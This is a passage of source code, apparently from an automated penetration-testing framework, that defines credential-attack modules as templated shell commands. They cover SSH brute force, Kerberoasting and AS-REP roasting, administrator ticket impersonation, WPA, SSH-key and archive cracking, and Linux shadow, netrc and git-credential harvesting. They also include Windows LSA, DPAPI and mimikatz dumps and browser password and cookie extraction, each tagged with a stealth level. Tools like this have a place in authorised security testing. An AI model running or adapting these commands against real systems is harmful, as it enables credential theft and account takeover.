            ("printf", "printf 'ncrack\\n' > {tmp}"),
            ("ncrack", "ncrack ssh://'{rhost}' -U '{username}' -P {wl:passwords} >> {tmp} 2>&1"),
            cl("Discovered credentials"),
        ], timeout_class="long"),
        op("Valid Bundle", "credentials_service_login_brute_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "cat {outdir}/credentials_service_login_brute_*.txt 2>/dev/null | grep -iE 'password:|host:' | sort -u > {artifacts}/service_valid.txt"),
            ("bash", "cat {artifacts}/service_valid.txt >> {tmp} 2>/dev/null"),
            cl("password:|host:"),
        ], artifact=("{artifacts}/service_valid.txt", "txt")),
    ], timeout=3600)

cap("credentials.kerberoast", "KERBEROAST",
    "Harvest and crack Kerberos service tickets and ASREP",
    "R3", "screaming", RHOST_CRED + [{"key": "domain", "type": "domain", "required": False}], [
        op("Spn Harvest", "credentials_kerberoast_spn.txt", [
            seed_r(),
            ("GetUserSPNs.py", "timeout 120 GetUserSPNs.py '{domain}/{username}:{password}' -dc-ip '{rhost}' -request -outputfile {artifacts}/kerberoast.txt >> {tmp} 2>&1"),
            cl("SPN|ServicePrincipalName|\\$krb5tgs"),
        ], timeout_class="long"),
        op("Spn Nxc", "credentials_kerberoast_nxc.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u '{username}' -p '{password}' --kerberoasting {artifacts}/kerb_nxc.txt >> {tmp} 2>&1"),
            cl("\\$krb5tgs|SUCCESS"),
        ], timeout_class="long"),
        op("Asrep Harvest", "credentials_kerberoast_asrep.txt", [
            seed_r(),
            ("GetNPUsers.py", "timeout 120 GetNPUsers.py '{domain}/' -usersfile {wl:users} -dc-ip '{rhost}' -no-pass -outputfile {artifacts}/asrep.txt >> {tmp} 2>&1"),
            cl("\\$krb5asrep"),
        ], success="krb5asrep", timeout_class="long"),
        op("Kerb Crack", "credentials_kerberoast_crack.txt", [
            seed_r(),
            ("hashcat", "hashcat -m 13100 -a 0 {artifacts}/kerberoast.txt {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            ("hashcat", "hashcat -m 13100 {artifacts}/kerberoast.txt --show --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Kerb Crack Rules", "credentials_kerberoast_crack_rules.txt", [
            seed_r(),
            ("hashcat", "hashcat -m 13100 -a 0 {artifacts}/kerberoast.txt {wl:rockyou} -r {wl:best64} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Asrep Crack", "credentials_kerberoast_asrep_crack.txt", [
            seed_r(),
            ("hashcat", "hashcat -m 18200 -a 0 {artifacts}/asrep.txt {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Delegation", "credentials_kerberoast_delegation.txt", [
            seed_r(),
            ("findDelegation.py", "timeout 120 findDelegation.py '{domain}/{username}:{password}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Unconstrained|Constrained|RBCD"),
        ], timeout_class="long"),
        op("Tgt Request", "credentials_kerberoast_tgt.txt", [
            seed_r(),
            ("getTGT.py", "timeout 90 getTGT.py '{domain}/{username}:{password}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Saving|ccache"),
        ], timeout_class="long"),
        op("St Request", "credentials_kerberoast_st.txt", [
            seed_r(),
            ("getST.py", "timeout 120 getST.py -spn 'cifs/{rhost}' -impersonate administrator '{domain}/{username}:{password}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Saving|ccache"),
        ], timeout_class="long"),
        op("Ticket Summary", "credentials_kerberoast_summary.txt", [
            seed_r(),
            ("bash", "cat {artifacts}/kerberoast.txt {artifacts}/asrep.txt 2>/dev/null | grep -oE '^\\$krb5[a-z]+\\$' | sort | uniq -c > {artifacts}/ticket_types.txt"),
            ("bash", "cat {artifacts}/ticket_types.txt >> {tmp} 2>/dev/null"),
            cl("krb5"),
        ], artifact=("{artifacts}/ticket_types.txt", "txt")),
        op("Cracked Bundle", "credentials_kerberoast_bundle.txt", [
            seed_r(),
            ("bash", "{ hashcat -m 13100 {artifacts}/kerberoast.txt --show --potfile-path {artifacts}/pot 2>/dev/null; hashcat -m 18200 {artifacts}/asrep.txt --show --potfile-path {artifacts}/pot 2>/dev/null; } > {artifacts}/kerb_cracked.txt"),
            ("sha256sum", "sha256sum {artifacts}/kerb_cracked.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/kerb_cracked.txt", "txt")),
        op("Spn Host Resolve", "credentials_kerberoast_resolve.txt", [
            seed_r(),
            ("dig", "dig +short A '{rhost}' >> {tmp} 2>&1"),
            cl("^[0-9]+\\."),
        ]),
    ], timeout=3600)

cap("credentials.wifi-handshake-crack", "WIFI HANDSHAKE CRACK",
    "Crack WPA and PMKID captures offline",
    "R1", "silent", [{"key": "capture", "type": "file", "required": True}], [
        op("Capture Check", "credentials_wifi_capture_check.txt", [
            ("printf", "printf 'cap=%s\\n' '{capture}' > {tmp}"),
            ("file", "file '{capture}' >> {tmp} 2>&1"),
            ("bash", "ls -la '{capture}' >> {tmp} 2>&1"),
            cl("pcap|capture|^[d-]"),
        ], network=False),
        op("Handshake Verify", "credentials_wifi_handshake_verify.txt", [
            ("printf", "printf 'verify\\n' > {tmp}"),
            ("aircrack-ng", "aircrack-ng '{capture}' 2>&1 | grep -iE 'handshake|network|essid' >> {tmp}"),
            cl("handshake|ESSID"),
        ], network=False),
        op("Convert 22000", "credentials_wifi_convert.txt", [
            ("printf", "printf 'convert\\n' > {tmp}"),
            ("hcxpcapngtool", "hcxpcapngtool -o {artifacts}/capture.22000 '{capture}' >> {tmp} 2>&1"),
            ("bash", "wc -l {artifacts}/capture.22000 >> {tmp} 2>/dev/null"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/capture.22000", "22000"), network=False),
        op("Wpa Crack", "credentials_wifi_wpa_crack.txt", [
            ("printf", "printf 'wpa\\n' > {tmp}"),
            ("hashcat", "hashcat -m 22000 -a 0 {artifacts}/capture.22000 {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            ("hashcat", "hashcat -m 22000 {artifacts}/capture.22000 --show --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long", network=False),
        op("Pmkid Crack", "credentials_wifi_pmkid_crack.txt", [
            ("printf", "printf 'pmkid\\n' > {tmp}"),
            ("hashcat", "hashcat -m 16800 -a 0 {artifacts}/capture.22000 {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long", network=False),
        op("Aircrack Crack", "credentials_wifi_aircrack.txt", [
            ("printf", "printf 'aircrack\\n' > {tmp}"),
            ("aircrack-ng", "-w {wl:rockyou} '{capture}' 2>&1 | grep -iE 'key found|founds' >> {tmp}"),
            cl("KEY FOUND|key found"),
        ], timeout_class="long", network=False),
        op("Essid List", "credentials_wifi_essid.txt", [
            ("printf", "printf 'essid\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'wlan.fc.type==0' -T fields -e wlan.ssid 2>/dev/null | sort -u >> {tmp}"),
            cl("^[A-Za-z0-9]"),
        ], network=False),
        op("Wpa Supplicant", "credentials_wifi_supplicant.txt", [
            ("printf", "printf 'supplicant\\n' > {tmp}"),
            ("bash", "grep -hE 'ssid|psk' /etc/wpa_supplicant/wpa_supplicant.conf 2>/dev/null >> {tmp}"),
            cl("ssid|psk"),
        ], network=False),
        op("Networkmanager", "credentials_wifi_nm.txt", [
            ("printf", "printf 'nm\\n' > {tmp}"),
            ("bash", "grep -rhE 'psk=|ssid=' /etc/NetworkManager/system-connections/ 2>/dev/null >> {tmp}"),
            cl("psk|ssid"),
        ], network=False),
        op("Saved Wifi", "credentials_wifi_saved.txt", [
            ("printf", "printf 'saved\\n' > {tmp}"),
            ("nmcli", "nmcli -s -g NAME,PASSWORD connection show 2>/dev/null >> {tmp}"),
            cl(":"),
        ], network=False),
        op("Cracked Key", "credentials_wifi_key.txt", [
            ("printf", "printf 'key\\n' > {tmp}"),
            ("bash", "hashcat -m 22000 {artifacts}/capture.22000 --show --potfile-path {artifacts}/pot 2>/dev/null > {artifacts}/wifi_key.txt"),
            ("bash", "cat {artifacts}/wifi_key.txt >> {tmp} 2>/dev/null"),
            cl(":"),
        ], artifact=("{artifacts}/wifi_key.txt", "txt"), network=False),
        op("Capture Inventory", "credentials_wifi_inventory.txt", [
            ("printf", "printf 'inventory\\n' > {tmp}"),
            ("bash", "ls -la {capture} {artifacts}/capture.22000 2>/dev/null >> {tmp}"),
            cl("^[d-]"),
        ], network=False),
    ], timeout=3600)

cap("credentials.ssh-key-crack", "SSH KEY CRACK",
    "Recover SSH key passphrases and prove key access",
    "R1", "silent", [{"key": "key", "type": "file", "required": True},
                     {"key": "rhost", "type": "target", "required": False}], [
        op("Key Inspect", "credentials_ssh_key_inspect.txt", [
            ("printf", "printf 'key=%s\\n' '{key}' > {tmp}"),
            ("file", "file '{key}' >> {tmp} 2>&1"),
            ("bash", "grep -c ENCRYPTED '{key}' >> {tmp} 2>/dev/null"),
            cl("PEM|OpenSSH|^[0-9]"),
        ], network=False),
        op("Key Fingerprint", "credentials_ssh_key_fingerprint.txt", [
            ("printf", "printf 'fp\\n' > {tmp}"),
            ("ssh-keygen", "ssh-keygen -lf '{key}' >> {tmp} 2>&1"),
            cl("SHA256|MD5"),
        ], network=False),
        op("To John Hash", "credentials_ssh_key_hash.txt", [
            ("printf", "printf 'hash\\n' > {tmp}"),
            ("ssh2john", "ssh2john '{key}' > {artifacts}/ssh.hash 2>> {tmp}"),
            ("bash", "wc -c {artifacts}/ssh.hash >> {tmp} 2>/dev/null"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/ssh.hash", "hash"), network=False),
        op("John Crack", "credentials_ssh_key_crack.txt", [
            ("printf", "printf 'crack\\n' > {tmp}"),
            ("john", "john --wordlist={wl:rockyou} --pot={artifacts}/john.pot {artifacts}/ssh.hash >> {tmp} 2>&1"),
            ("john", "john --show --pot={artifacts}/john.pot {artifacts}/ssh.hash >> {tmp} 2>&1"),
            cl(":"),
        ], timeout_class="long", network=False),
        op("Hashcat Crack", "credentials_ssh_key_hashcat.txt", [
            ("printf", "printf 'hashcat\\n' > {tmp}"),
            ("hashcat", "hashcat -m 22931 -a 0 {artifacts}/ssh.hash {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long", network=False),
        op("Show Pass", "credentials_ssh_key_show.txt", [
            ("printf", "printf 'show\\n' > {tmp}"),
            ("john", "john --show --pot={artifacts}/john.pot {artifacts}/ssh.hash >> {tmp} 2>&1"),
            cl(":"),
        ], network=False),
        op("Key Auth Test", "credentials_ssh_key_auth.txt", [
            ("printf", "printf 'auth\\n' > {tmp}"),
            ("bash", "timeout 20 ssh -i '{key}' -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=8 'root@{rhost}' id >> {tmp} 2>&1"),
            cl("uid=|Permission denied"),
        ]),
        op("Key Verbose", "credentials_ssh_key_verbose.txt", [
            ("printf", "printf 'verbose\\n' > {tmp}"),
            ("bash", "timeout 20 ssh -v -i '{key}' -o BatchMode=yes -o ConnectTimeout=8 'root@{rhost}' id 2>&1 | grep -iE 'offer|accept|denied' >> {tmp}"),
            cl("Server accepts|denied"),
        ]),
        op("Host Keyscan", "credentials_ssh_key_hostkey.txt", [
            ("printf", "printf 'hostkey\\n' > {tmp}"),
            ("ssh-keyscan", "timeout 20 ssh-keyscan '{rhost}' >> {tmp} 2>&1"),
            cl("ssh-rsa|ssh-ed25519"),
        ]),
        op("Key Sweep", "credentials_ssh_key_sweep.txt", [
            ("printf", "printf 'sweep\\n' > {tmp}"),
            ("bash", "find /home /root -maxdepth 4 -name 'id_*' -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Key Bundle", "credentials_ssh_key_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ echo '# key'; cat '{key}'; echo '# fingerprint'; ssh-keygen -lf '{key}' 2>/dev/null; } > {artifacts}/key_bundle.txt"),
            ("sha256sum", "sha256sum {artifacts}/key_bundle.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/key_bundle.txt", "txt"), network=False),
    ], timeout=3600)

cap("credentials.zip-archive-crack", "ZIP ARCHIVE CRACK",
    "Recover passwords from encrypted archives",
    "R0", "silent", [{"key": "archive", "type": "file", "required": True}], [
        op("Archive Check", "credentials_zip_check.txt", [
            ("printf", "printf 'archive=%s\\n' '{archive}' > {tmp}"),
            ("file", "file '{archive}' >> {tmp} 2>&1"),
            ("unzip", "unzip -l '{archive}' >> {tmp} 2>&1"),
            cl("Zip|Archive|Length"),
        ], network=False),
        op("Zip To Hash", "credentials_zip_hash.txt", [
            ("printf", "printf 'hash\\n' > {tmp}"),
            ("zip2john", "zip2john '{archive}' > {artifacts}/zip.hash 2>> {tmp}"),
            ("bash", "wc -c {artifacts}/zip.hash >> {tmp} 2>/dev/null"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/zip.hash", "hash"), network=False),
        op("John Crack", "credentials_zip_john.txt", [
            ("printf", "printf 'john\\n' > {tmp}"),
            ("john", "john --wordlist={wl:rockyou} --pot={artifacts}/john.pot {artifacts}/zip.hash >> {tmp} 2>&1"),
            ("john", "john --show --pot={artifacts}/john.pot {artifacts}/zip.hash >> {tmp} 2>&1"),
            cl(":"),
        ], timeout_class="long", network=False),
        op("Hashcat Crack", "credentials_zip_hashcat.txt", [
            ("printf", "printf 'hashcat\\n' > {tmp}"),
            ("hashcat", "hashcat -m 17200 -a 0 {artifacts}/zip.hash {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long", network=False),
        op("Fcrackzip", "credentials_zip_fcrack.txt", [
            ("printf", "printf 'fcrack\\n' > {tmp}"),
            ("fcrackzip", "-D -p {wl:rockyou} -u '{archive}' >> {tmp} 2>&1"),
            cl("PASSWORD FOUND"),
        ], timeout_class="long", network=False),
        op("Rar To Hash", "credentials_zip_rar.txt", [
            ("printf", "printf 'rar\\n' > {tmp}"),
            ("rar2john", "rar2john '{archive}' > {artifacts}/rar.hash 2>> {tmp}"),
            cl("^\\$rar"),
        ], artifact=("{artifacts}/rar.hash", "hash"), network=False),
        op("7z List", "credentials_zip_7z.txt", [
            ("printf", "printf '7z\\n' > {tmp}"),
            ("7z", "7z l '{archive}' >> {tmp} 2>&1"),
            cl("Date|Name|Size"),
        ], network=False),
        op("Extract Try", "credentials_zip_extract.txt", [
            ("printf", "printf 'extract\\n' > {tmp}"),
            ("bash", "mkdir -p {artifacts}/out && unzip -o -P \"$(john --show --pot={artifacts}/john.pot {artifacts}/zip.hash 2>/dev/null | cut -d: -f2 | head -1)\" '{archive}' -d {artifacts}/out >> {tmp} 2>&1"),
            ("bash", "find {artifacts}/out -type f | wc -l >> {tmp}"),
            cl("inflating|extracting|^[0-9]"),
        ], network=False),
        op("Cracked Record", "credentials_zip_record.txt", [
            ("printf", "printf 'record\\n' > {tmp}"),
            ("bash", "john --show --pot={artifacts}/john.pot {artifacts}/zip.hash 2>/dev/null > {artifacts}/zip_password.txt"),
            ("bash", "cat {artifacts}/zip_password.txt >> {tmp} 2>/dev/null"),
            cl(":"),
        ], artifact=("{artifacts}/zip_password.txt", "txt"), network=False),
        op("Brute Mask", "credentials_zip_mask.txt", [
            ("printf", "printf 'mask\\n' > {tmp}"),
            ("hashcat", "hashcat -m 17200 -a 3 {artifacts}/zip.hash '?d?d?d?d' --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|Exhausted"),
        ], timeout_class="long", network=False),
        op("Verify Open", "credentials_zip_verify.txt", [
            ("printf", "printf 'verify\\n' > {tmp}"),
            ("bash", "p=$(john --show --pot={artifacts}/john.pot {artifacts}/zip.hash 2>/dev/null | cut -d: -f2 | head -1); [ -n \"$p\" ] && unzip -t -P \"$p\" '{archive}' 2>&1 | tail -3 >> {tmp}"),
            cl("No errors|testing"),
        ], network=False),
    ], timeout=3600)

cap("credentials.credential-dump-linux", "CREDENTIAL DUMP LINUX",
    "Harvest local Linux credential material",
    "R2", "low", [{"key": "path", "type": "path", "required": False, "default": "/home"}], [
        op("Shadow Read", "credentials_linux_shadow.txt", [
            ("printf", "printf 'shadow\\n' > {tmp}"),
            ("bash", "head -40 /etc/shadow 2>/dev/null >> {tmp}"),
            cl("\\$[0-9a-z]\\$|^[a-z]"),
        ], network=False),
        op("Unshadow", "credentials_linux_unshadow.txt", [
            ("printf", "printf 'unshadow\\n' > {tmp}"),
            ("bash", "unshadow /etc/passwd /etc/shadow 2>/dev/null > {artifacts}/unshadow.txt"),
            ("bash", "wc -l {artifacts}/unshadow.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/unshadow.txt", "txt"), network=False),
        op("Shadow Crack", "credentials_linux_crack.txt", [
            ("printf", "printf 'crack\\n' > {tmp}"),
            ("john", "john --wordlist={wl:rockyou} --pot={artifacts}/john.pot {artifacts}/unshadow.txt >> {tmp} 2>&1"),
            ("john", "john --show --pot={artifacts}/john.pot {artifacts}/unshadow.txt >> {tmp} 2>&1"),
            cl(":"),
        ], timeout_class="long", network=False),
        op("Netrc", "credentials_linux_netrc.txt", [
            ("printf", "printf 'netrc\\n' > {tmp}"),
            ("bash", "cat {path}/.netrc ~/.netrc 2>/dev/null >> {tmp}"),
            cl("machine|login|password"),
        ], network=False),
        op("Git Creds", "credentials_linux_git.txt", [
            ("printf", "printf 'git\\n' > {tmp}"),
            ("bash", "cat {path}/.git-credentials ~/.git-credentials 2>/dev/null >> {tmp}"),
            cl("https://|@"),
        ], network=False),
        op("Histories", "credentials_linux_history.txt", [
            ("printf", "printf 'history\\n' > {tmp}"),
            ("bash", "grep -rhE 'pass|mysql|ssh -' {path}/.*history ~/.*history 2>/dev/null | head -40 >> {tmp}"),
            cl("pass|mysql|ssh"),
        ], network=False),
        op("Db History", "credentials_linux_dbhistory.txt", [
            ("printf", "printf 'dbhistory\\n' > {tmp}"),
            ("bash", "cat {path}/.mysql_history {path}/.psql_history 2>/dev/null | grep -iE 'identified|password|user' | head -30 >> {tmp}"),
            cl("password|identified|user"),
        ], network=False),
        op("Wp Config", "credentials_linux_wpconfig.txt", [
            ("printf", "printf 'wpconfig\\n' > {tmp}"),
            ("bash", "find /var/www {path} -maxdepth 5 -name 'wp-config.php' 2>/dev/null | head -3 | xargs -r grep -hE 'DB_PASSWORD|DB_USER' >> {tmp}"),
            cl("DB_PASSWORD|DB_USER"),
        ], network=False),
        op("Keyring", "credentials_linux_keyring.txt", [
            ("printf", "printf 'keyring\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 4 \\( -name '*.keyring' -o -name 'kwallet*' -o -name 'login.keyring' \\) 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Chrome Login Data", "credentials_linux_chrome.txt", [
            ("printf", "printf 'chrome\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 6 -name 'Login Data' 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Cred Bundle", "credentials_linux_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ echo '# shadow'; head -40 /etc/shadow 2>/dev/null; echo '# netrc'; cat ~/.netrc 2>/dev/null; echo '# git'; cat ~/.git-credentials 2>/dev/null; } > {artifacts}/linux_creds.txt"),
            ("sha256sum", "sha256sum {artifacts}/linux_creds.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/linux_creds.txt", "txt"), network=False),
    ])

cap("credentials.windows-credential-sweep", "WINDOWS CREDENTIAL SWEEP",
    "Sweep Windows credential stores and saved secrets",
    "R2", "screaming", RHOST_CRED, [
        op("Lsa Dump", "credentials_windows_lsa.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --lsa >> {tmp} 2>&1"),
            cl(F_HASH),
        ]),
        op("Dpapi Dump", "credentials_windows_dpapi.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --dpapi >> {tmp} 2>&1"),
            cl(F_HASH),
        ]),
        op("Cred Manager", "credentials_windows_credman.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M mimikatz -o COMMAND='sekurlsa::credman' >> {tmp} 2>&1"),
            cl("Password|Username|domain"),
        ], timeout_class="long"),
        op("Logon Passwords", "credentials_windows_logon.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M mimikatz -o COMMAND='sekurlsa::logonpasswords' >> {tmp} 2>&1"),
            cl(F_HASH),
        ], timeout_class="long"),
        op("Lsassy", "credentials_windows_lsassy.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M lsassy >> {tmp} 2>&1"),
            cl(F_HASH),
        ], timeout_class="long"),
        op("Cmdkey", "credentials_windows_cmdkey.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'cmdkey /list' >> {tmp} 2>&1"),
            cl("Target:|User:"),
        ]),
        op("Vault Enum", "credentials_windows_vault.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'dir C:\\Users\\%USERNAME%\\AppData\\Local\\Microsoft\\Vault' >> {tmp} 2>&1"),
            cl("Directory|File"),
        ]),
        op("Autologon", "credentials_windows_autologon.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\"' >> {tmp} 2>&1"),
            cl("DefaultUserName|DefaultPassword"),
        ]),
        op("Unattend", "credentials_windows_unattend.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'type C:\\Windows\\Panther\\Unattend.xml' >> {tmp} 2>&1"),
            cl("Password|Username"),
        ]),
        op("Scheduled Tasks", "credentials_windows_tasks.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'schtasks /query /fo LIST' >> {tmp} 2>&1"),
            cl("TaskName|Run As"),
        ]),
        op("Cred Bundle", "credentials_windows_bundle.txt", [
            seed_r(),
            ("bash", "cat {outdir}/credentials_windows_*.txt 2>/dev/null | grep -iE 'password|ntlm|:[0-9a-f]{32}:' | sort -u > {artifacts}/win_creds.txt"),
            ("bash", "cat {artifacts}/win_creds.txt >> {tmp} 2>/dev/null"),
            ("bash", "wc -l {artifacts}/win_creds.txt >> {tmp}"),
            cl("^[0-9]|password"),
        ], artifact=("{artifacts}/win_creds.txt", "txt")),
        op("Guard Check", "credentials_windows_guard.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'reg query HKLM\\SYSTEM\\CurrentControlSet\\Control\\LSA /v RunAsPPL' >> {tmp} 2>&1"),
            cl("RunAsPPL|0x1"),
        ]),
    ], timeout=3600)

cap("credentials.keystores-cert-pull", "KEYSTORES CERT PULL",
    "Extract keys and certificates from disk",
    "R1", "silent", [{"key": "path", "type": "path", "required": False, "default": "/"}], [
        op("Pem Sweep", "credentials_keystore_pem.txt", [
            ("printf", "printf 'pem\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 6 -name '*.pem' -type f 2>/dev/null | head -50 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Keystore Sweep", "credentials_keystore_jks.txt", [
            ("printf", "printf 'jks\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 6 \\( -name '*.jks' -o -name '*.keystore' -o -name '*.pfx' -o -name '*.p12' \\) -type f 2>/dev/null | head -50 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Private Key Sweep", "credentials_keystore_privkey.txt", [
            ("printf", "printf 'priv\\n' > {tmp}"),
            ("bash", "grep -rl 'BEGIN.*PRIVATE KEY' /etc /home /root /opt /srv 2>/dev/null | head -40 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Ssl Dir", "credentials_keystore_ssldir.txt", [
            ("printf", "printf 'ssl\\n' > {tmp}"),
            ("bash", "ls -la /etc/ssl/private/ /etc/ssl/certs/ 2>/dev/null | head -40 >> {tmp}"),
            cl("^[d-]"),
        ], network=False),
        op("Cert Inspect", "credentials_keystore_inspect.txt", [
            ("printf", "printf 'inspect\\n' > {tmp}"),
            ("bash", "f=$(find {path} -maxdepth 4 -name '*.crt' -o -maxdepth 4 -name '*.pem' 2>/dev/null | head -1); [ -n \"$f\" ] && openssl x509 -in \"$f\" -noout -subject -issuer -dates >> {tmp} 2>&1"),
            cl("subject|issuer|notAfter"),
        ], network=False),
        op("Key Perms", "credentials_keystore_perms.txt", [
            ("printf", "printf 'perms\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 5 -name '*.pem' -o -maxdepth 5 -name '*.key' 2>/dev/null | head -20 | xargs -r stat -c '%a %U %n' >> {tmp}"),
            cl("^[0-7]{3,4} "),
        ], network=False),
        op("Gpg Keys", "credentials_keystore_gpg.txt", [
            ("printf", "printf 'gpg\\n' > {tmp}"),
            ("bash", "gpg --list-secret-keys 2>/dev/null | head -20 >> {tmp}"),
            cl("sec|uid"),
        ], network=False),
        op("Ssh Keys", "credentials_keystore_ssh.txt", [
            ("printf", "printf 'ssh\\n' > {tmp}"),
            ("bash", "find /home /root -maxdepth 4 -name 'id_*' -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Pfx Inspect", "credentials_keystore_pfx.txt", [
            ("printf", "printf 'pfx\\n' > {tmp}"),
            ("bash", "f=$(find {path} -maxdepth 5 -name '*.pfx' 2>/dev/null | head -1); [ -n \"$f\" ] && openssl pkcs12 -in \"$f\" -nokeys -passin pass: -info 2>&1 | head -20 >> {tmp}"),
            cl("MAC|friendlyName|Certificate"),
        ], network=False),
        op("Keystore List", "credentials_keystore_list.txt", [
            ("printf", "printf 'list\\n' > {tmp}"),
            ("bash", "f=$(find {path} -maxdepth 5 -name '*.jks' 2>/dev/null | head -1); [ -n \"$f\" ] && keytool -list -keystore \"$f\" -storepass changeit 2>&1 | head -20 >> {tmp}"),
            cl("Keystore|Alias"),
        ], network=False),
        op("Key Bundle", "credentials_keystore_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 5 \\( -name '*.pem' -o -name '*.key' -o -name '*.pfx' \\) 2>/dev/null | head -20 > {artifacts}/key_inventory.txt"),
            ("sha256sum", "sha256sum {artifacts}/key_inventory.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/key_inventory.txt", "txt"), network=False),
    ])

cap("credentials.browser-password-extract", "BROWSER PASSWORD EXTRACT",
    "Extract browser saved passwords and session data",
    "R1", "silent", [{"key": "path", "type": "path", "required": False, "default": "/home"}], [
        op("Login Db Find", "credentials_browser_find.txt", [
            ("printf", "printf 'find\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 7 -name 'Login Data' -o -maxdepth 7 -name 'logins.json' 2>/dev/null | head -30 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Chrome Login Data", "credentials_browser_chrome.txt", [
            ("printf", "printf 'chrome\\n' > {tmp}"),
            ("bash", "f=$(find {path} -maxdepth 7 -name 'Login Data' 2>/dev/null | head -1); [ -n \"$f\" ] && cp \"$f\" {artifacts}/LoginData && sqlite3 {artifacts}/LoginData 'select origin_url,username_value from logins;' >> {tmp} 2>&1"),
            cl("http|@"),
        ], network=False),
        op("Firefox Logins", "credentials_browser_firefox.txt", [
            ("printf", "printf 'firefox\\n' > {tmp}"),
            ("bash", "f=$(find {path} -maxdepth 7 -name 'logins.json' 2>/dev/null | head -1); [ -n \"$f\" ] && cat \"$f\" >> {tmp}"),
            cl("hostname|username"),
        ], network=False),
        op("Chrome Key", "credentials_browser_key.txt", [
            ("printf", "printf 'key\\n' > {tmp}"),
            ("bash", "f=$(find {path} -maxdepth 6 -name 'Local State' 2>/dev/null | head -1); [ -n \"$f\" ] && grep -o '\"encrypted_key\":\"[^\"]*\"' \"$f\" >> {tmp}"),
            cl("encrypted_key"),
        ], network=False),
        op("Cookies Db", "credentials_browser_cookies.txt", [
            ("printf", "printf 'cookies\\n' > {tmp}"),
            ("bash", "f=$(find {path} -maxdepth 7 -name 'Cookies' 2>/dev/null | head -1); [ -n \"$f\" ] && cp \"$f\" {artifacts}/Cookies && sqlite3 {artifacts}/Cookies 'select host_key,name from cookies limit 40;' >> {tmp} 2>&1"),
            cl("^[a-z0-9.-]+\\|"),
        ], network=False),
        op("Profile List", "credentials_browser_profiles.txt", [
            ("printf", "printf 'profiles\\n' > {tmp}"),
            ("bash", "ls -1 {path}/.config/google-chrome/ {path}/.mozilla/firefox/ 2>/dev/null >> {tmp}"),
            cl("^[A-Za-z]"),
        ], network=False),
        op("Chromium Variants", "credentials_browser_variants.txt", [
            ("printf", "printf 'variants\\n' > {tmp}"),
            ("bash", "for d in .config/chromium .config/BraveSoftware .config/microsoft-edge; do [ -d \"{path}/$d\" ] && echo \"found $d\"; done >> {tmp}"),
            cl("found "),
        ], network=False),
        op("Firefox Key4", "credentials_browser_key4.txt", [
